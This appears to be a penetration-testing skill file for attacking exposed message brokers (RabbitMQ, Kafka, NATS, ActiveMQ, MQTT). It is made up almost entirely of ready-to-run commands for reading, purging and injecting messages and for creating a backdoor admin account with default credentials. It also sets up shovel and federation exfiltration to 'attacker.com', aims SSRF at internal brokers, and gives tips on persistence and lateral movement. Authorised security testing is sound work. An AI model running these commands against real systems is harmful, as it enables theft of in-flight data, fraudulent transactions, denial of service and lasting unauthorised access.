---
name: message-broker-exposure
aliases: ["message-broker-exposure"]
category: vulnerabilities
description: Message broker unauthorized access — RabbitMQ management API, Kafka broker exposure, NATS/JetStream, ActiveMQ/Artemis, message interception, queue poisoning, and admin console exploitation
depends_on: [information-disclosure, ssrf]
---

# Message Broker Unauthorized Access

Message brokers are the circulatory system of distributed architectures. They carry every message between services — API requests, payment events, user data, credentials in config payloads. An exposed broker lets you read every message in flight and inject your own. Authentication is optional on most brokers, and even when enabled, the management consoles are frequently exposed without it.

## Discovery

### Port Matrix

```
RabbitMQ:      5672/TCP (AMQP), 15672/TCP (Management HTTP), 15692/TCP (Prometheus)
               25672/TCP (Clustering), 61613/TCP (STOMP), 1883/TCP (MQTT)
Kafka:         9092/TCP (plaintext), 9093/TCP (TLS), 9094/TCP (SASL)
               2181/TCP (ZooKeeper, legacy), 8082/TCP (Schema Registry), 9021/TCP (Control Center)
NATS:          4222/TCP (client), 8222/TCP (HTTP monitoring), 6222/TCP (cluster)
ActiveMQ:      61616/TCP (OpenWire), 8161/TCP (Admin console), 5672/TCP (AMQP)
               61613/TCP (STOMP), 1883/TCP (MQTT)
Mosquitto:     1883/TCP (MQTT), 8883/TCP (MQTT/TLS), 9001/TCP (WebSocket)
Redis Pub/Sub: 6379/TCP (covered in the `redis-memcached-exposure` skill)
```

### Detection

```bash
# RabbitMQ Management API
curl -s http://<target>:15672/api/overview
# Unauthenticated returns full cluster overview

# RabbitMQ AMQP port — banner sometimes leaks version
nc -nv <target> 5672 </dev/null
# AMQP header starts with "AMQP\x09\x01" etc.

# Kafka bootstrap
echo "test" | nc -nv <target> 9092
# Kafka responds with correlation ID errors that confirm it's Kafka

# NATS monitoring
curl -s http://<target>:8222/varz

# ActiveMQ admin console
curl -s http://<target>:8161/

# MQTT broker
mosquitto_sub -h <target> -t '#' -v 2>/dev/null
# '#' is the MQTT wildcard — subscribes to ALL topics
```

## RabbitMQ Attack Vectors

### 1. Management API Unauthenticated Access

The RabbitMQ Management Plugin (port 15672) has NO authentication by default. If exposed:

```bash
# Cluster overview
curl -s http://<target>:15672/api/overview | jq .

# List all vhosts
curl -s http://<target>:15672/api/vhosts | jq .

# List all queues (across all vhosts)
curl -s http://<target>:15672/api/queues | jq '.[] | {name, vhost, messages_ready, consumers}'

# List all exchanges
curl -s http://<target>:15672/api/exchanges | jq '.[] | {name, vhost, type}'

# List all bindings — reveals full message routing topology
curl -s http://<target>:15672/api/bindings | jq .

# List all connections — shows connected clients, IPs, user agents
curl -s http://<target>:15672/api/connections | jq '.[] | {user, peer_host, state, channels}'

# List all channels
curl -s http://<target>:15672/api/channels | jq '.[] | {user, number, prefetch_count, state}'

# List users (if authenticated)
curl -s -u guest:guest http://<target>:15672/api/users | jq .
```

### 2. Message Interception (Get from Queue)

```bash
# Get messages from a queue without consuming (non-destructive)
curl -s -X POST 'http://<target>:15672/api/queues/%2F/<queue_name>/get' \
    -H 'Content-Type: application/json' \
    -d '{"count": 100, "ackmode": "ack_requeue_true", "encoding": "auto"}' | jq .

# %2F is URL-encoded "/" (default vhost)
# For other vhosts: /api/queues/<vhost>/<queue>/get

# Consume and remove messages (destructive)
curl -s -X POST 'http://<target>:15672/api/queues/%2F/<queue_name>/get' \
    -H 'Content-Type: application/json' \
    -d '{"count": 100, "ackmode": "ack_requeue_false", "encoding": "auto"}' | jq .

# Purge entire queue
curl -s -X DELETE 'http://<target>:15672/api/queues/%2F/<queue_name>/contents'
```

### 3. Message Injection (Publish)

```bash
# Publish to an exchange
curl -s -X POST 'http://<target>:15672/api/exchanges/%2F/<exchange>/publish' \
    -H 'Content-Type: application/json' \
    -d '{
        "properties": {},
        "routing_key": "<routing_key>",
        "payload": "{\"user_id\": 1, \"action\": \"transfer\", \"amount\": 999999}",
        "payload_encoding": "string"
    }'

# Publish directly to a queue
curl -s -X POST 'http://<target>:15672/api/queues/%2F/<queue>/publish' \
    -H 'Content-Type: application/json' \
    -d '{
        "properties": {"content_type": "application/json"},
        "routing_key": "<queue>",
        "payload": "malicious payload here",
        "payload_encoding": "string"
    }'
```

### 4. Default Credentials

```bash
# guest:guest is the default admin account
curl -s -u guest:guest http://<target>:15672/api/whoami

# Common RabbitMQ credentials
# guest:guest, admin:admin, rabbitmq:rabbitmq, admin:rabbitmq
# <company_name>:<company_name>, monitoring:monitoring

# If guest:guest works, create a new admin user
curl -s -u guest:guest -X PUT 'http://<target>:15672/api/users/attacker' \
    -H 'Content-Type: application/json' \
    -d '{"password": "pwned123", "tags": "administrator"}'

# Grant full permissions
curl -s -u guest:guest -X PUT 'http://<target>:15672/api/permissions/%2F/attacker' \
    -H 'Content-Type: application/json' \
    -d '{"configure": ".*", "write": ".*", "read": ".*"}'
```

### 5. Shovel/Federation Plugin Abuse

```bash
# Create a shovel to exfiltrate messages to attacker's broker
curl -s -u guest:guest -X PUT 'http://<target>:15672/api/parameters/shovel/%2F/exfil_shovel' \
    -H 'Content-Type: application/json' \
    -d '{
        "value": {
            "src-uri": "amqp://localhost",
            "src-queue": "target_queue",
            "dest-uri": "amqp://attacker.com",
            "dest-queue": "exfiltrated"
        }
    }'

# Federation upstream — mirrors messages to attacker
curl -s -u guest:guest -X PUT 'http://<target>:15672/api/parameters/federation-upstream/%2F/upstream' \
    -H 'Content-Type: application/json' \
    -d '{"value": {"uri": "amqp://attacker.com", "expires": 3600000}}'
```

## Kafka Attack Vectors

### 1. Unauthenticated Broker Access

Kafka before 0.9 had no authentication. Many deployments still don't:

```bash
# List topics
kafka-topics.sh --bootstrap-server <target>:9092 --list

# Describe a topic
kafka-topics.sh --bootstrap-server <target>:9092 --describe --topic <topic_name>

# List consumer groups
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --list

# Describe consumer group — shows lag, current offset
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --describe --group <group_name>

# Consume messages from a topic
kafka-console-consumer.sh --bootstrap-server <target>:9092 \
    --topic <topic_name> \
    --from-beginning \
    --max-messages 100
```

### 2. Direct Access via Raw Socket (No Kafka CLI)

```bash
# Kafka protocol is binary — use kcat (formerly kafkacat) for raw access
kcat -b <target>:9092 -L  # List metadata
kcat -b <target>:9092 -t <topic> -C -o beginning -c 100  # Consume 100 messages

# Raw socket approach — fetch topic metadata
# The Kafka protocol uses a specific binary format
# Tools like kcat or python+kafka-python are needed for reliable interaction
```

### 3. Kafka REST Proxy

```bash
# If Confluent REST Proxy is exposed (default port 8082):
# List topics
curl -s http://<target>:8082/topics

# Get topic metadata
curl -s http://<target>:8082/topics/<topic_name>

# Consume messages via REST
curl -s -X POST 'http://<target>:8082/consumers/attacker_group' \
    -H 'Content-Type: application/vnd.kafka.v2+json' \
    -d '{"name": "attacker_instance", "format": "json", "auto.offset.reset": "earliest"}'

curl -s -X POST 'http://<target>:8082/consumers/attacker_group/instances/attacker_instance/subscription' \
    -H 'Content-Type: application/vnd.kafka.v2+json' \
    -d '{"topics": ["<target_topic>"]}'

curl -s 'http://<target>:8082/consumers/attacker_group/instances/attacker_instance/records' \
    -H 'Accept: application/vnd.kafka.json.v2+json'

# Schema Registry
curl -s http://<target>:8081/subjects  # List schemas
curl -s http://<target>:8081/subjects/<subject>/versions/latest  # Get latest schema
```

### 4. ZooKeeper Exposure (Kafka < 3.0)

```bash
# ZooKeeper default port 2181
echo "stat" | nc -nv <target> 2181

# List Kafka broker IDs
echo "ls /brokers/ids" | nc -nv <target> 2181

# List topics
echo "ls /brokers/topics" | nc -nv <target> 2181

# Get controller info
echo "get /controller" | nc -nv <target> 2181

# Connect via zkCli
zkCli.sh -server <target>:2181
ls /
get /brokers/ids/0
get /config/topics/<topic_name>
```

## NATS/JetStream Attack Vectors

### NATS (port 4222 client, 8222 monitoring)

```bash
# NATS monitoring endpoint — NO auth by default
curl -s http://<target>:8222/varz | jq .
curl -s http://<target>:8222/connz | jq .  # Active connections
curl -s http://<target>:8222/routez | jq .  # Cluster routes
curl -s http://<target>:8222/subsz | jq .  # Subscriptions

# Subscribe to subjects via NATS CLI
nats sub -s nats://<target>:4222 ">"  # ">" wildcard matches ALL subjects
nats sub -s nats://<target>:4222 "*.>"  # All subjects within any token

# Publish messages
nats pub -s nats://<target>:4222 "order.created" '{"user_id": 1, "amount": 999}'

# Request-reply — send request and get response
nats request -s nats://<target>:4222 "user.lookup" '{"id": 1}'
```

### JetStream (NATS persistence layer)

```bash
# List streams
nats stream ls -s nats://<target>:4222 2>/dev/null

# List consumers on a stream
nats consumer ls -s nats://<target>:4222 <stream_name> 2>/dev/null

# Read messages from a stream
nats stream view -s nats://<target>:4222 <stream_name> 2>/dev/null
```

## ActiveMQ / Artemis Attack Vectors

### Admin Console Exploitation

```bash
# ActiveMQ admin console — default port 8161
curl -s http://<target>:8161/admin/

# Default credentials
# admin:admin, admin:password, user:user, system:manager

# If authenticated — full broker control
# Queue browser: http://<target>:8161/admin/queues.jsp
# Send message: http://<target>:8161/admin/send.jsp

# ActiveMQ Jolokia endpoint (JMX over HTTP)
curl -s http://<target>:8161/api/jolokia/list  # List all MBeans
# Jolokia can invoke MBean operations — potential RCE

# ActiveMQ CVE-2023-46604 (RCE via OpenWire)
# Affects Apache ActiveMQ < 5.15.16, < 5.16.7, < 5.17.6, < 5.18.3
# Exploit: send crafted OpenWire packet with class that triggers deserialization
```

### MQTT Broker Exposure

```bash
# Mosquitto / MQTT brokers on 1883
# Subscribe to ALL topics
mosquitto_sub -h <target> -t '#' -v
# '#' = multi-level wildcard (all topics)
# '+' = single-level wildcard

# Publish message
mosquitto_pub -h <target> -t 'sensitive/topic' -m '{"action": "evil"}'

# Check for authentication
mosquitto_sub -h <target> -t '$SYS/#' -v
# $SYS topics reveal broker internals — connected clients, message rates, uptime
```

## SSRF to Message Broker Exploitation

### SSRF to RabbitMQ Management API

```
# If the target app has SSRF and can reach internal RabbitMQ:
http://vulnerable.com/proxy?url=http://127.0.0.1:15672/api/queues
http://vulnerable.com/proxy?url=http://127.0.0.1:15672/api/queues/%2F/sensitive_queue/get
```

### SSRF to Kafka / ZooKeeper

These use binary protocols — SSRF over HTTP can't directly speak them. But:
- Kafka REST Proxy on 8082 IS HTTP — SSRF works directly
- ZooKeeper four-letter words (stat, dump, envi) work over TCP from the target

### AMQP via CRLF Injection

If SSRF supports CRLF injection:
```
http://vulnerable.com/fetch?url=http://127.0.0.1:5672/%0D%0A<AMQP_FRAME>
# This is complex — AMQP is a binary protocol with specific framing
# Prefer targeting the HTTP management API instead
```

## Testing Methodology

### Discovery
- [ ] Scan broker ports: 5672, 15672, 9092, 2181, 4222, 8222, 61616, 8161, 1883
- [ ] Banner grab each port
- [ ] Check HTTP management APIs for unauthenticated access
- [ ] Test default credentials (guest:guest, admin:admin)

### Data Exposure
- [ ] RabbitMQ: GET /api/queues → list all queues → POST /get on each
- [ ] Kafka: list topics → consume from each topic
- [ ] Kafka REST: /topics, /consumers endpoints
- [ ] NATS: /varz, subscribe with ">" wildcard
- [ ] MQTT: subscribe with "#" wildcard

### Write Access
- [ ] RabbitMQ: POST publish to exchanges/queues
- [ ] Kafka: produce to topics
- [ ] NATS: pub to subjects
- [ ] MQTT: pub to topics

### Admin/Configuration Access
- [ ] RabbitMQ: GET /api/users, /api/vhosts, /api/permissions
- [ ] Kafka: describe consumer groups, create/delete topics
- [ ] ZooKeeper: four-letter words, zkCli access

### Persistence / Lateral Movement
- [ ] RabbitMQ: create shovel/federation to attacker broker
- [ ] RabbitMQ: create admin user if guest has administrator tag
- [ ] ActiveMQ: Jolokia endpoint, CVE-2023-46604

## Validation

- **Message interception**: Read messages from target queues/topics/subjects
- **Message injection**: Published message and confirmed it was consumed by services
- **Admin access**: Created/deleted queues, topics, or users
- **Data exfiltration**: Configured shovel or mirror to attacker-controlled broker

## Impact

- Full message content exposure (API payloads, user data, credentials)
- Message injection leading to command execution in consuming services
- Queue/topic deletion — denial of service for dependent services
- Persistent exfiltration via shovel/federation/mirroring
- Lateral movement to all services connected to the broker

## Pro Tips

1. RabbitMQ Management API on 15672 is the #1 broker exposure — it's a full admin REST API with zero authentication by default
2. RabbitMQ guest:guest works more often than any other default credential in infrastructure — it's the literal default since RabbitMQ 1.0
3. MQTT "#" subscribes to ALL topics on the broker — one command, full message interception
4. Kafka without authentication lets you consume AND produce — inject malicious events into every service in the ecosystem
5. NATS monitoring on 8222 reveals every connected client, their subscriptions, and message throughput — pure recon gold
6. ActiveMQ's admin console on 8161 has a "Send Message" form with a GUI — you don't even need curl
7. ZooKeeper `dump` four-letter word reveals active sessions including their IPs — useful for target list enumeration
8. If you find RabbitMQ credentials in an environment variable, check if the same credentials work on the management API — often the same user has the `administrator` tag
